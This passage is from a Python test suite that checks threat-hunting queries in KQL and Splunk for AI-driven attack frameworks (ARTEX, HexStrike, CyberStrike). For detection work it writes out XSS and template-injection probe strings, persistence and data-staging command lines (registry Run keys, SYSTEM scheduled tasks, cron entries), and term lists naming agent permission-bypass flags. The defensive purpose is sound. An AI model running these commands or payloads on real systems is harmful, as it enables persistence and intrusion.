            v.lower() + "*" for v in re.findall(r'InitiatingProcessFileName startswith "([^"]+)"', k)}
        spl_writers = self._in_list(s, "Processes.process_name") | {
            v.lower() for v in re.findall(r'Processes\.process_name="([^"]+\*)"', s)}
        self.assertGreater(len(kql_writers), 5)
        self.assertEqual(spl_writers, kql_writers)
        # File events read without their action count a deletion as a write; the pack has shipped
        # that shape before (CLAUDE.md, "A review finding is a class").
        self.assertIn('ActionType in ("FileCreated", "FileModified", "FileRenamed")', k)
        self.assertIn('Filesystem.action IN ("created","modified")', s)
        # Grouping by a hash a sensor may leave empty would pool every unhashed file into one key,
        # and three web servers writing any PHP file in 15 minutes would match.
        self.assertIn('iff(isnotempty(SHA256), SHA256, strcat("name:", tolower(FileName)))', k)
        # The test read "none" alone until 2026-12-12: file_hash is a field the data model fills
        # with the word "unknown" (MissingValueTests gives the source), so "none" never came and
        # every unhashed file shared one key.
        self.assertIn('fillnull_value="none"', s)
        self.assertIn('key = if(file_hash="none" OR file_hash="unknown", "name:" . lower(file_name), file_hash)', s)

    def test_the_families_and_ranges_of_h_agt_066_are_the_same(self):
        # Elastic's ES|QL hunt (2026-11-13): six user-agent prefixes in five families, and the
        # private, loopback, link-local, CGNAT and multicast ranges it leaves out.
        k, s = self.kql["H-AGT-066"], self.spl["H-AGT-066"]
        prefixes = set(re.findall(r'ua startswith "([^"]+)"', k))
        self.assertEqual(len(prefixes), 6)
        self.assertEqual(set(re.findall(r'like\(ua, "([^"%]+)%"\)', s)), prefixes)
        self.assertEqual({v.lower() for v in re.findall(r'Web\.http_user_agent="([^"*]+)\*"', s)}, prefixes)
        ranges = set(re.findall(r'"([0-9a-f:.]+/\d+)"', k))
        self.assertEqual(len(ranges), 13)
        self.assertEqual(set(re.findall(r'cidrmatch\("([^"]+)", src\)', s)), ranges)

    # Added 2026-12-05: H-AGT-067 to H-AGT-072.

    @staticmethod
    def _case_terms(text, var, pattern):
        """Literal arguments of `var <op> "..."` (KQL) or like(var, "...") (SPL), lower-cased."""
        return {v.lower() for v in re.findall(re.escape(var) + pattern, text)}

    def test_the_signals_of_h_agt_067_are_the_same_and_the_base_search_admits_each(self):
        k, s = self.kql["H-AGT-067"], self.spl["H-AGT-067"]
        kql_terms = self._case_terms(k, "cmd", r' contains "([^"]+)"')
        self.assertEqual(len(kql_terms), 25)
        # REGRESSION: Morpheus's own hunt for this (AAH-011) had these three for two weeks before this one did. The first is
        # not found by the term without "allow": the two dashes stand elsewhere.
        self.assertLessEqual({"--allow-dangerously-skip-permissions", "--dangerously-bypass-hook-trust", "--allow-all-urls"}, kql_terms)
        self.assertEqual({v.strip("%") for v in self._case_terms(s, "like(cmd", r', "(%[^"%]+%)"\)')}, kql_terms)
        self.assertEqual(set(re.findall(r'cmd contains "[^"]+", "([^"]+)"', k)),
                         set(re.findall(r'like\(cmd, "%[^"%]+%"\), "([^"]+)"', s)))
        # tstats can only return what its where clause admits: a branch joined by "or" needs every
        # term there, a branch joined by "and" needs one of them.
        base = {v.lower() for v in re.findall(r'Processes\.process="\*([^"*]+)\*"', s)}
        branches = re.findall(r'^\s+(cmd contains .*?), "[^"]+",\s*$', k, re.M)
        self.assertEqual(len(branches), 16)
        for b in branches:
            terms = {v.lower() for v in re.findall(r'contains "([^"]+)"', b)}
            if " or " in b:
                self.assertLessEqual(terms, base, b)
            else:
                self.assertTrue(terms & base, b)

    def test_the_tools_and_scripts_of_h_agt_068_are_the_same(self):
        k, s = self.kql["H-AGT-068"], self.spl["H-AGT-068"]
        tools = {v.lower() for v in re.findall(r'"([^"]+)"', re.search(r"let tools = dynamic\(\[(.*?)\]\);", k, re.S).group(1))}
        self.assertEqual(len(tools), 31)
        self.assertEqual(self._in_list(s, "Processes.process_name"), tools)
        self.assertEqual({v.lower() for v in re.findall(r'"([^"]+)"', re.search(r"where in\(probed, ([^)]*)\)", s).group(1))}, tools)
        # Names with everyday uses are left out on purpose (the hunt's header says which).
        self.assertFalse(tools & {"curl", "wget", "strings", "tcpdump", "httpx", "python", "git"})
        self.assertEqual(set(re.findall(r'ProcessCommandLine contains "(hexstrike_\w+)"', k)),
                         set(re.findall(r'Processes\.process="\*(hexstrike_\w+)\*"', s)))
        self.assertIn("LocalPort == 8888", k)

    def test_the_port_window_of_h_agt_069_excludes_the_ranges_h_agt_066_does(self):
        k, s = self.kql["H-AGT-069"], self.spl["H-AGT-069"]
        self.assertIn('RemoteIPType == "Public"', k)
        ranges = set(re.findall(r'cidrmatch\("([^"]+)", src\)', self.spl["H-AGT-066"]))
        self.assertEqual(len(ranges), 13)
        self.assertEqual(set(re.findall(r'cidrmatch\("([^"]+)", dest\)', s)), ranges)
        # The firewall leg (perimeter logs, no endpoint sensor) excludes the same ranges.
        self.assertEqual(set(re.findall(r'"([0-9a-f:.]+/\d+)"', k)), ranges)
        # The tstats prefilter must admit the whole window before the numeric test narrows it.
        self.assertIn("(All_Traffic.dest_port=28* OR All_Traffic.dest_port=29*)", s)

    def test_the_persistence_terms_of_h_agt_070_are_the_same(self):
        k, s = self.kql["H-AGT-070"], self.spl["H-AGT-070"]
        kql_terms = self._case_terms(k, "cmd", r' contains "([^"]+)"')
        self.assertEqual(kql_terms, {"@reboot", "crontab", ".bashrc", "nohup", "# cs"})
        self.assertEqual({v.strip("%") for v in self._case_terms(s, "like(cmd", r', "(%[^"%]+%)"\)')}, kql_terms)
        self.assertIn('FileName == ".bashrc" or FolderPath startswith "/var/spool/cron/"', k)
        self.assertIn('(Filesystem.file_name=".bashrc" OR Filesystem.file_path="/var/spool/cron/*")', s)

    def test_the_internal_ranges_of_h_agt_071_are_the_same(self):
        k, s = self.kql["H-AGT-071"], self.spl["H-AGT-071"]
        kql_ranges = set(re.findall(r'"(\d+\.\d+\.\d+\.\d+/\d+)"', re.search(r"ipv4_is_in_any_range\(SrcIpAddr, ([^)]*)\)", k).group(1)))
        self.assertEqual(len(kql_ranges), 3)
        self.assertEqual(set(re.findall(r'cidrmatch\("([^"]+)", src\)', s)), kql_ranges)

    def test_the_families_of_h_agt_072_are_elastics_and_the_same(self):
        k, s = self.kql["H-AGT-072"], self.spl["H-AGT-072"]
        kql = ({("startswith", v) for v in re.findall(r'ua startswith "([^"]+)"', k)}
               | {("contains", v) for v in re.findall(r'ua contains "([^"]+)"', k)}
               | {("equals", v) for v in re.findall(r'ua == "([^"]+)"', k)})
        spl = ({("startswith", v) for v in re.findall(r'like\(ua, "([^"%]+)%"\)', s)}
               | {("contains", v) for v in re.findall(r'like\(ua, "%([^"%]+)%"\)', s)}
               | {("equals", v) for v in re.findall(r'ua="([^"]+)"', s)})
        self.assertEqual(len(kql), 7)
        self.assertEqual(spl, kql)
        families = {"ARTEX", "AntiFox", "ScopeWeaver", "CyberStrikeAI", "HexStrike"}
        k_case = re.search(r"Framework = case\((.*?), \"\"\)", k, re.S).group(1)
        s_case = re.search(r"framework = case\((.*)", s).group(1)
        self.assertEqual(set(re.findall(r'"\)?, "([A-Z]\w+)"', k_case)), families)
        self.assertEqual(set(re.findall(r'"\)?, "([A-Z]\w+)"', s_case)), families)
        # The raw search narrows on terms before the case statement runs, so each pattern needs one.
        terms = re.search(r"\) \(([a-z]+(?: OR [a-z]+)+)\)", s).group(1).split(" OR ")
        for _, v in kql:
            self.assertTrue(any(t in v for t in terms), v)

    # Added 2026-12-05 (perimeter logs): H-AGT-073 to H-AGT-076, and the indicator rows behind them.

    def _let(self, text, name):
        m = re.search(r"let " + re.escape(name) + r" = dynamic\(\[(.*?)\]\);", text, re.S)
        self.assertIsNotNone(m, name)
        return {v.lower() for v in re.findall(r'"([^"]+)"', m.group(1))}

    @staticmethod
    def _quoted(text, pattern):
        """Lower-cased quoted values inside the first match of `pattern`'s group 1."""
        return {v.lower() for v in re.findall(r'"([^"]+)"', re.search(pattern, text).group(1))}

    def test_the_waf_hunt_drops_a_port_the_same_way_on_both_platforms(self):
        # ModSecurity v2 writes [client address:port] first; v3 and the iRule write no port. An
        # IPv6 client has many colons and is kept as written, on both platforms.
        k, s = self.kql["H-AGT-073"], self.spl["H-AGT-073"]
        self.assertIn('Client = coalesce(iff(countof(Token, ":") == 1, tostring(split(Token, ":")[0]), Token), Src)', k)
        self.assertIn('client = coalesce(if(mvcount(split(client_token, ":")) = 2, mvindex(split(client_token, ":"), 0), client_token), src)', s)
        self.assertIn("| where Families >= 2", k)

    def test_the_routes_and_markers_of_h_agt_074_are_the_same_and_are_the_indicator_rows(self):
        k, s = self.kql["H-AGT-074"], self.spl["H-AGT-074"]
        console, hexf, own = self._let(k, "console_routes"), self._let(k, "hex_families"), self._let(k, "hex_own")
        self.assertEqual((len(console), len(hexf), len(own)), (5, 16, 5))
        self.assertLessEqual(own, hexf)
        self.assertEqual(self._in_list(s, "Web.uri_path"), console)
        self.assertEqual(self._quoted(s, r"in\(path, ([^)]*)\)"), console)
        self.assertEqual({v.lower() for v in re.findall(r'Web\.uri_path="(/api/[^"*]+)\*"', s)}, hexf)
        self.assertEqual(self._quoted(s, r"in\(family, ([^)]*)\)"), hexf)
        self.assertEqual({"/api/" + v for v in re.search(r'"\^/api/\(([^)]*)\)\$"', s).group(1).split("|")}, own)
        beacons = set(re.search(r'@"\^\((/check_in[^)]*)\)\(\?:/\|\$\)"', k).group(1).split("|"))
        self.assertEqual(beacons, {"/check_in", "/tasks", "/result", "/upload"})
        self.assertEqual(self._quoted(s, r"in\(beacon, ([^)]*)\)"), beacons)
        self.assertEqual(set(re.findall(r'Web\.uri_path="(/[a-z_]+)\*"', s)), beacons)
        # Markers and URLs: the case() each platform names them in, and what its prefilter admits.
        marks = dict(re.findall(r'Lower contains "([^"]+)", "([^"]+)"', k))
        self.assertEqual({a for a, b in marks.items() if a != b}, set())
        self.assertEqual(len(marks), 6)
        self.assertEqual({v for v in re.findall(r'like\(lower_url, "%([^"%]+)%"\)', s)}, set(marks))
        self.assertEqual({v.lower() for v in re.findall(r'Web\.url="\*([^"*]+)\*"', s)}, set(marks))
        self.assertEqual({v.lower() for v in re.findall(r'Url contains "([^"]+)"', k)}, set(marks))
        terms = self._quoted(k, r"Url has_any \(([^)]*)\)")
        for route in console | hexf | beacons:
            self.assertIn(route.split("/")[1], terms, f"{route}: the prefilter does not admit it")
        # Each list is the indicator file's: the ARTEX routes are row /exploration/intents's
        # context, the beacon paths row /check_in's, and every marker or URL is in a row's value.
        with open(IOCS, newline="") as fh:
            rows = list(csv.DictReader(fh))
        intents = next(r for r in rows if r["value"] == "/exploration/intents")
        self.assertEqual({p for p in console if p in intents["value"] + " " + intents["context"]}, console)
        check_in = next(r for r in rows if r["value"] == "/check_in")
        self.assertEqual({p for p in beacons if p in check_in["value"] + " " + check_in["context"]}, beacons)
        values = [r["value"].lower() for r in rows if r["type"] in ("canary_string", "url")]
        for m in marks:
            self.assertTrue(any(m in v for v in values), f"{m}: no canary_string or url row")
        self.assertLessEqual({r["value"].lower() for r in rows if r["type"] == "url"}, set(marks))

    def test_the_family_and_beacon_patterns_of_h_agt_074_agree_on_every_path(self):
        # KQL takes the group with extract(); Splunk needs a full-string replace(), which returns
        # the path unchanged when it does not match. Both then keep only a listed value.
        k, s = self.kql["H-AGT-074"], self.spl["H-AGT-074"]
        hexf = self._let(k, "hex_families")
        beacons = {"/check_in", "/tasks", "/result", "/upload"}
        for kql_name, spl_name, keep in (("Hex", "family", hexf), ("Beacon", "beacon", beacons)):
            kx = re.search(kql_name + r' = extract\(@"([^"]+)", 1, Path\)', k).group(1)
            sx = re.search(r"eval " + spl_name + r' = replace\(path, "([^"]+)", "\\1"\)', s).group(1)
            for path in ("/api/tools", "/api/tools/nmap", "/api/toolsx", "/api/vuln-intel/cve", "/apix/tools",
                         "/api/", "/check_in", "/check_in/7", "/check_inx", "/tasks/12", "/result", "/upload/a",
                         "/uploads", "/", "/api/ctf/x/y", "/api/tools.php", "/check_in.php"):
                m = re.search(kx, path)
                kv = m.group(1) if m else ""
                sv = re.sub(sx, r"\1", path) if re.search(sx, path) else path
                self.assertEqual(kv if kv in keep else None, sv if sv in keep else None, f"{kql_name} {path}")

    def test_h_agt_075_reads_every_address_row_the_sweep_leaves_out(self):
        import fnmatch
        k, s = self.kql["H-AGT-075"], self.spl["H-AGT-075"]
        with open(IOCS, newline="") as fh:
            rows = list(csv.DictReader(fh))
        with open(ASSETS / "lookups" / "agt_iocs.csv", newline="") as fh:
            swept = {r["ioc"].lower() for r in csv.DictReader(fh)}
        singles, ranges = set(), set()
        for r in rows:
            v = r["value"].lower()
            if r["type"] in ("ipv4", "ipv6") and v not in swept:
                singles.add(v)
            elif r["type"] == "cidr":
                m = re.fullmatch(r"(\d+\.\d+\.\d+\.)0/24", v)
                self.assertIsNotNone(m, f"{v}: only a /24 is read as a range here")
                ranges.add((m.group(1), 0, 255))
            elif r["type"] == "ipv4_range":
                m = re.fullmatch(r"(\d+\.\d+\.\d+\.)(\d+)-(\d+)", v)
                ranges.add((m.group(1), int(m.group(2)), int(m.group(3))))
        self.assertEqual((len(singles), len(ranges)), (22, 4))
        self.assertEqual(self._let(k, "singles"), singles)
        self.assertEqual(self._quoted(s, r"where in\(lower\(address\), (.*?)\) OR"), singles)
        self.assertEqual({(n, int(a), int(b)) for n, a, b in
                          re.findall(r'\(Net == "([^"]+)" and Octet >= (\d+) and Octet <= (\d+)\)', k)}, ranges)
        self.assertEqual({(n, int(a), int(b)) for n, a, b in
                          re.findall(r'\(net="([^"]+)" AND octet>=(\d+) AND octet<=(\d+)\)', s)}, ranges)
        self.assertEqual(self._let(k, "nets"), {n for n, _a, _b in ranges})
        # Each tstats prefilter must admit every address before the exact test narrows it.
        for field in ("All_Traffic.src", "All_Traffic.dest", "Web.src", "Web.dest"):
            self.assertEqual(self._in_list(s, field), singles, field)
            wild = re.findall(re.escape(field) + r'="([^"]+)"', s)
            for net, low, high in ranges:
                for octet in range(low, high + 1):
                    self.assertTrue(any(fnmatch.fnmatchcase(f"{net}{octet}", w) for w in wild), f"{field} {net}{octet}")

    def test_h_agt_076_reads_every_fingerprint_row(self):
        k, s = self.kql["H-AGT-076"], self.spl["H-AGT-076"]
        with open(IOCS, newline="") as fh:
            rows = list(csv.DictReader(fh))
        ja4 = {r["value"] for r in rows if r["type"] == "ja4"}
        self.assertEqual(len(ja4), 3)
        self.assertEqual(self._let(k, "ja4"), ja4)
        self.assertLessEqual(ja4, set(re.findall(r'\* has "(t13d[^"]+)"', k)))
        self.assertLessEqual(ja4, set(re.search(r"earliest=-30d@d \(([^)]*)\)", s).group(1).split(" OR ")))
        self.assertEqual(set(re.search(r'match\(_raw, "(t13d[^"]+)"\)', s).group(1).split("|")), ja4)
        # The other signals, read with the hunt's own patterns against the rows they stand for.
        kql_rx = dict((b, a) for a, b in re.findall(r'Row matches regex @"([^"]+)", "([^"]+)"', k))
        self.assertEqual(len(kql_rx), 5)
        headers = [r["value"] for r in rows if r["type"] == "http_header"]
        header = next(v for v in headers if 'realm="ARTEX"' in v)
        bearer = next(v for v in headers if "artex-mcp" in v)
        console = next(v for v in headers if v.startswith("X-Artex-Auth"))
        subject = next(r["value"] for r in rows if r["type"] == "tls_subject")
        for name, hit, miss in (("ARTEX basic-auth challenge", header, 'WWW-Authenticate: Basic realm="ARTEXPO"'),
                                ("ARTEX MCP endpoint bearer challenge", bearer, 'WWW-Authenticate: Bearer realm="artex-mcpx"'),
                                ("ARTEX console auth header", console, "X-Artex-Authority: basic"),
                                ("ARTEX console certificate", subject, "C=US, O=ARTEXIA"),
                                ("CyberStrikeAI name (certificate or user agent)", "CN=CyberStrikeAI", "CN=CyberStrike")):
            self.assertRegex(hit, kql_rx[name], name)
            self.assertNotRegex(miss, kql_rx[name], name)
            self.assertIn('match(_raw, "%s"), "%s"' % (kql_rx[name], name), s)

    def test_h_agt_076_names_the_bearer_challenge_before_the_basic_one(self):
        # REGRESSION: the pattern written for Unit 42's Basic realm="ARTEX" ends at a word boundary,
        # so it also matches Bearer realm="artex-mcp", the header ARTEX's MCP endpoint sends
        # (server/mcp_server.go in failsafe-security/artex), and from 2026-12-05 the hunt reported
        # that header as a basic-auth challenge. case() returns its first match, so the bearer
        # pattern has to stand first on both platforms. The same source's console sends
        # Basic realm="Restricted", which neither realm pattern matches; the X-Artex-Auth header
        # sent with it is what the hunt reads.
        k, s = self.kql["H-AGT-076"], self.spl["H-AGT-076"]
        kql_rx = dict((b, a) for a, b in re.findall(r'Row matches regex @"([^"]+)", "([^"]+)"', k))
        bearer, basic = 'WWW-Authenticate: Bearer realm="artex-mcp"', kql_rx["ARTEX basic-auth challenge"]
        self.assertRegex(bearer, basic, "the premise of this test: the basic pattern matches the bearer header")
        for text in (k, s):
            self.assertLess(text.index("ARTEX MCP endpoint bearer challenge"), text.index("ARTEX basic-auth challenge"))
        restricted = 'WWW-Authenticate: Basic realm="Restricted", charset="UTF-8"'
        for name in ("ARTEX basic-auth challenge", "ARTEX MCP endpoint bearer challenge"):
            self.assertNotRegex(restricted, kql_rx[name], name)

    # ----- H-AGT-082 to H-AGT-084, added 2026-12-10 from two tools' public source code -----

    def test_the_user_agent_pool_of_h_agt_082_is_the_same(self):
        # Twenty strings copied from internal/httpidentity/useragent.go in failsafe-security/artex,
        # whose HTTP_USER_AGENT.md counts them: 12 Chrome, 4 Edge, 3 Firefox, 1 Safari. One string
        # mistyped on one platform and that platform counts one pool agent fewer.
        k, s = self.kql["H-AGT-082"], self.spl["H-AGT-082"]
        pool = self._let(k, "artex_pool")
        self.assertEqual(len(pool), 20)
        spl = {v.lower() for v in re.findall(r'"([^"]+)"', re.search(r"in\(http_user_agent, ([^|]*?)\), 1, 0\)", s).group(1))}
        self.assertEqual(spl, pool)
        edge = {v for v in pool if "edg/" in v}
        firefox = {v for v in pool if "firefox/" in v}
        safari = {v for v in pool if "version/" in v}
        self.assertEqual((len(pool - edge - firefox - safari), len(edge), len(firefox), len(safari)), (12, 4, 3, 1))
        # Both platforms keep the same user agents before counting: a browser's, and not a crawler's.
        self.assertIn('HttpUserAgent startswith "Mozilla/5.0 (" and HttpUserAgent !contains "compatible;"', k)
        self.assertIn('Web.http_user_agent="Mozilla/5.0 (*" Web.http_user_agent!="*compatible;*"', s)
        for v in pool:
            self.assertTrue(v.startswith("mozilla/5.0 (") and "compatible;" not in v, v)

    @staticmethod
    def _twin_rx(rx):
        """A Splunk expression as the KQL one: \\z for the end, and no group name."""
        return re.sub(r"\(\?<\w+>", "(", rx).replace("\\z", "$")

    def test_the_probe_pattern_of_h_agt_083_is_the_waf_rule_s_and_reads_what_the_tool_sends(self):
        # One pattern in four places: W-AGT-016 in the ModSecurity file and the iRule (pinned to
        # each other in test_waf_engines), and this hunt on both platforms. The strings are built
        # as packages/cyberstrike/src/tool/inject-probe builds them in CyberStrikeus/CyberStrike.
        k, s = self.kql["H-AGT-083"], self.spl["H-AGT-083"]
        kx = re.search(r'let probe = @"([^"]+)";', k).group(1)
        sx = re.search(r'rex field=lower_url "(\(\?<marker>[^"]+)"', s).group(1)
        self.assertEqual(self._twin_rx(sx), kx)
        waf = (ASSETS / "waf" / "modsecurity-agentic.conf").read_text()
        wx = re.search(r'"@rx \(\?i\)\(\?:(data-p=[^"]+)\)" \\\n\s+"id:9907016,', waf).group(1)
        self.assertEqual("(" + wx.replace("(?:", "(").replace("`", "\\x60").replace("'", "\\x27") + ")", kx)
        n = "m0a1b2c3d4e"
        # Every spelling of a script call in payloads/xss.ts, one line each, and the other probes'
        # strings as their files write them. REGRESSION: the first version of this list was written
        # from memory, held three forms the tool does not send, and missed three it does (the
        # alert, (alert) and top['al'+'ert'] spellings), which the pattern did not match.
        payloads = ["<svg/data-p=%s>" % n, "\"><svg data-p=%s>" % n, "</textarea><svg data-p=%s>" % n,
                    "<svg onload=alert(%s)>" % n, "<a href=javascript:alert(%s)>x</a>" % n,
                    "<svg onload=\\u0061lert(%s)>" % n, "<svg onload=top['al'+'ert'](%s)>" % n,
                    "<svg onload=(alert)(%s)>" % n, "\" onerror=alert&#40;%s&#41; x=\"" % n,
                    "<svg onload=confirm(%s)>" % n, "<img src=x onerror=print(%s)>" % n,
                    "<svg onload=prompt(%s)>" % n, "<svg onload=alert(`%s`)>" % n,
                    "<svg onload=alert(/%s/.source)>" % n, "\";alert(unescape(`%s`))//" % n,
                    "1\r\nSet-Cookie: crlf%s=1" % n, "{{7919*6841}}", "<%= 7919*6841 %>", "[[${7919*6841}]]",
                    "{{ 7919191|add:6841 }}", "{% set _p=7919*6841 %}{{_p}}"]
        # The tool sets a query parameter with URL.searchParams.set (mutate.ts), which writes a
        # space as + and encodes every character but letters, digits and * - . _ ; the hunts decode
        # and lower-case the URL before the pattern reads it.
        sent = ["/search?q=" + urllib.parse.quote_plus(p, safe="*") for p in payloads] + ["/uploads/cs_up%s.php" % n]
        for url in sent:
            for decode in (urllib.parse.unquote, urllib.parse.unquote_plus):
                self.assertRegex(decode(url).lower(), kx, url)
        for url in ("/p?x=data-p=m0a1b2c3d4", "/p?x=data-p=m0a1b2c3d4ef", "/p?x=alert(1)", "/p?x=alert(document.cookie)",
                    "/p?x=alert(message)", "/p?x=(alert)(1)", "/p?x=crlf%s=2" % n, "/uploads/cs_up.php", "/p?x=7919-6841",
                    "/static/main.m0a1b2c3d4e.js", "/p?x=expert(%s" % n[:-1]):
            self.assertNotRegex(url, kx, url)
        # The bare marker, a parameter's whole value. Three or more different ones are asked for.
        kn = re.search(r'Nonce = extract\(@"([^"]+)", 1, Lower\)', k).group(1)
        sn = re.search(r'rex field=lower_url "(\[\?&\][^"]+)"', s).group(1)
        self.assertEqual(self._twin_rx(sn), kn)
        for url, want in (("/p?q=%s" % n, n), ("/p?a=1&q=%s&b=2" % n, n), ("/p?q=%s#top" % n, n), ("/p?q=%sf" % n, None),
                          ("/p?q=x%s" % n, None), ("/p/%s" % n, None), ("/p?q=m0a1b2c3d4", None)):
            m = re.search(kn, url)
            self.assertEqual(m.group(1) if m else None, want, url)
        # What the base search lets through is what the pattern can match: each string sent holds
        # one of the short strings both platforms filter on first, and the two lists are one list.
        stems = set(re.findall(r'Url contains "([^"]+)"', k))
        self.assertEqual(set(re.findall(r'Web\.url="\*([^"*]+)\*"', s)), stems)
        for url in sent + ["/p?q=%s" % n]:
            self.assertTrue(any(stem in url for stem in stems), url)
        for text in (k, s):
            self.assertIn("CSPROBE", text)

    CS_COMMANDS = (
        # (command line as packages/cyberstrike/src/tool builds it, the signal it must be given)
        (r'reg add "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v CyberStrikeUpdate /t REG_SZ /d "c:\p.exe" /f', "CyberStrike default name in a command line"),
        (r'mofcomp C:\Users\a\AppData\Local\Temp\cs.mof', "CyberStrike default name in a command line"),
        (r"powershell -c Set-WmiInstance -Class __EventFilter -Arguments @{Name='CS_Filter_upd'}", "CyberStrike default name in a command line"),
        (r'schtasks /Create /TN \Microsoft\Windows\upd /XML C:\Users\a\AppData\Local\Temp\cs_task_upd.xml /F', "CyberStrike default name in a command line"),
        (r'schtasks /create /tn "cs_ppid" /tr "cmd.exe /c whoami" /sc once /st 00:00 /ru SYSTEM /f', "CyberStrike default name in a command line"),
        (r'sc create csRdpHijack binPath= "cmd.exe /c tscon 2 /dest:console" start= demand', "CyberStrike default name in a command line"),
        (r'certutil -encode "c:\secret.txt" "C:\Users\a\AppData\Local\Temp\cs-b64.txt"', "CyberStrike default name in a command line"),
        (r'bitsadmin /create csupload', "CyberStrike default name in a command line"),
        (r'cmd /c copy "c:\p.exe" "C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\WindowsUpdate.exe" /Y', "CyberStrike default name in a command line"),
        (r'reg add "HKLM\SOFTWARE\Microsoft\Active Setup\Installed Components\{Microsoft-Update-Security}" /v StubPath /d c:\p.exe /f', "CyberStrike default name in a command line"),
        ("sh -c echo '* * * * * root /tmp/p' > /etc/cron.d/cs_persist", "CyberStrike default name in a command line"),
        ("tee /etc/udev/rules.d/99-cs-persist.rules", "CyberStrike default name in a command line"),
        ("tee /etc/apt/apt.conf.d/99cs-update", "CyberStrike default name in a command line"),
        ("systemctl enable cs-sock.socket", "CyberStrike default name in a command line"),
        ("tar czf /tmp/out/cs_stage_1765300000.tar.gz /home", "CyberStrike default name in a command line"),
        ("mkfifo /dev/shm/.cs_pipe_4312", "CyberStrike default name in a command line"),
        # The four Linux names that are only defaults, with what the source writes beside them.
        ("systemctl enable cs-update.service", "CyberStrike default name in a command line"),
        ("systemctl --user enable cs-user-update.service", "CyberStrike default name in a command line"),
        ("sh -c cat > /etc/init.d/cs-daemon", "CyberStrike default name in a command line"),
        ("chmod +x /etc/update-motd.d/99-cs-update", "CyberStrike default name in a command line"),
        (r'bitsadmin /setnotifycmdline "WindowsUpdateCheck" "cmd.exe" "cmd.exe /c c:\p.exe"', "BITS job given a command to run"),
        (r'schtasks /Create /TN "\Microsoft\Windows\upd" /TR "cmd.exe /c c:\p.exe" /SC ONLOGON /RU "SYSTEM" /RL HIGHEST /F',
         "task created at the top of the Microsoft Windows task folder"),
        (r'schtasks /Create /TN \Microsoft\Windows\upd /XML C:\t.xml /F', "task created at the top of the Microsoft Windows task folder"),
        (r'reg add "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\Microsoft\Windows\upd" /v SD /t REG_BINARY /d 0100 /f',
         "SD value written under the TaskCache tree"),
        # What must be given no signal.
        (r'schtasks /Create /TN "\Microsoft\Windows\Defrag\ScheduledDefrag" /TR defrag.exe /SC WEEKLY', None),
        (r'schtasks /Create /TN "\MyCompany\Backup" /TR backup.exe /SC DAILY', None),
        (r'schtasks /Query /TN "\Microsoft\Windows\upd"', None),
        (r'bitsadmin /create /download job1', None),
        (r'reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\Microsoft\Windows\upd" /v SDDL', None),
        (r'python manage.py docs_task_runner', None),
        (r'msbuild app.csproj /p:Configuration=Release', None),
        (r'C:\Windows\System32\wuauclt.exe /UpdateDeploymentProvider WindowsUpdate.dll', None),
    )

    def test_h_agt_084_names_each_command_the_tool_s_source_writes(self):
        k, s = self.kql["H-AGT-084"], self.spl["H-AGT-084"]
        names = re.search(r'let cs_names = @"([^"]+)";', k).group(1)
        # The same expression in each place it is used: three legs in Splunk, three in KQL by name.
        self.assertEqual(k.count("matches regex cs_names"), 3)
        self.assertEqual(s.count('"' + names + '"'), 3)
        tn = re.search(r'and Cmd matches regex @"(/tn[^"]+)"', k).group(1)
        sd = re.search(r'Cmd contains "tree" and Cmd matches regex @"([^"]+)"', k).group(1)
        self.assertIn('match(cmd, "%s")' % tn.replace("$", "\\z"), s)
        self.assertIn('match(cmd, "%s")' % sd.replace("$", "\\z"), s)

        def signal(cmd):
            c = cmd.lower()
            if re.search(names, c):
                return "CyberStrike default name in a command line"
            if "bitsadmin" in c and "/setnotifycmdline" in c:
                return "BITS job given a command to run"
            if "schtasks" in c and "/create" in c and re.search(tn, c):
                return "task created at the top of the Microsoft Windows task folder"
            if "taskcache" in c and "tree" in c and re.search(sd, c):
                return "SD value written under the TaskCache tree"
            return None

        stems = set(re.findall(r'ProcessCommandLine contains "([^"]+)"', k))
        self.assertGreater(len(stems), 10)
        self.assertEqual(set(re.findall(r'Processes\.process="\*([^"*]+)\*"', s)), stems)
        for cmd, want in self.CS_COMMANDS:
            self.assertEqual(signal(cmd), want, cmd)
            if want:
                # The base search has to let the command through before the pattern can name it.
                self.assertTrue(any(stem in cmd.lower() for stem in stems), cmd)
                self.assertIn('"%s"' % want, k)
                self.assertIn('"%s"' % want, s)
        # Registry keys and value names, and file paths, as the two other legs build their text.
        for text in (r"hklm\software\microsoft\windows\currentversion\run cyberstrikeupdate",
                     r"hklm\system\currentcontrolset\control\print\monitors\cyberstrikemon driver",
                     r"hklm\software\microsoft\netsh cyberstrikehelper",
                     r"hklm\system\currentcontrolset\services\w32time\timeproviders\cyberstriketimeprovider dllname",
                     r"hklm\software\microsoft\active setup\installed components\{microsoft-update-security} stubpath",
                     r"hklm\software\microsoft\windows nt\currentversion\winlogon\notify\cyberstrike dllname",
                     "/etc/cron.d/cs_persist", "/etc/xinetd.d/cs_backdoor", "/etc/systemd/system/cs-sock@.service",
                     "/etc/logrotate.d/cs_persist", "/var/log/cs_persist.log", "/dev/shm/.cs_sock_812",
                     "/etc/systemd/system/cs-update.service", "/home/a/.config/systemd/user/cs-user-update.service",
                     "/etc/init.d/cs-daemon", "/etc/update-motd.d/99-cs-update",
                     r"c:\users\a\appdata\roaming\microsoft\windows\start menu\programs\startup/windowsupdate.lnk"):
            self.assertRegex(text, names, text)
        for text in (r"hklm\software\microsoft\active setup\installed components\{89820200-ecbd-11cf-8b85-00aa005b4383} stubpath",
                     r"c:\windows\softwaredistribution\download/windowsupdate.log", "/etc/cron.d/docs_persist",
                     "/home/a/src/metrics_task_runner.py", r"c:\program files\cyberstrikeai\panel.exe",
                     "/etc/systemd/system/docs-update.service", "/usr/bin/cs-update", "/etc/init.d/docs-daemon",
                     "/etc/update-motd.d/99-update"):
            self.assertNotRegex(text, names, text)
        # The file legs let through the same names on both platforms, and every name the source fixes.
        prefixes = set(re.findall(r'FileName startswith "([^"]+)"', k))
        self.assertEqual(set(re.findall(r'Filesystem\.file_name="([^"*]+)\*"', s)), prefixes)
        for name in ("cs_persist", "cs.mof", "cs-b64.txt", "cs_task_upd.xml", "cs-sock.socket", "cs_backdoor", "cs_stage_1.tar.gz",
                     ".cs_sock_812", "99-cs-persist.rules", "99cs-update", "WindowsUpdate.exe", "WindowsUpdate.lnk",
                     "cs-update.service", "cs-user-update.service", "cs-daemon", "99-cs-update"):
